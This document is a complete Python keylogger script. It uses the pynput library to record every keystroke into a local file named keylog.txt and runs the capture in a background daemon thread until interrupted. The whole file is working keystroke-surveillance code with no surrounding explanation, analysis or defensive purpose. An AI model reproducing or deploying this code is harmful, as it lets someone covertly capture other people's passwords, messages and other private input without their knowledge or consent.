import threading

def on_press(key):
    try:
        with open("keylog.txt", "a") as log_file:
            log_file.write(f"{key.char} ")
    except AttributeError:
        with open("keylog.txt", "a") as log_file:
            log_file.write(f"[{key}] ")

def run_keylogger():
    from pynput import keyboard
    listener = keyboard.Listener(on_press=on_press)
    listener.daemon = True
    listener.start()
    listener.join()

def start_in_background():
    t = threading.Thread(target=run_keylogger, daemon=True)
    t.start()

if __name__ == "__main__":
    print("Keylogger is running in the background. Press Ctrl+C to exit.")
    start_in_background()
    # Keep main thread alive to allow background keylogger to run.
    try:
        while True:
            pass
    except KeyboardInterrupt:
        print("Keylogger stopped.")


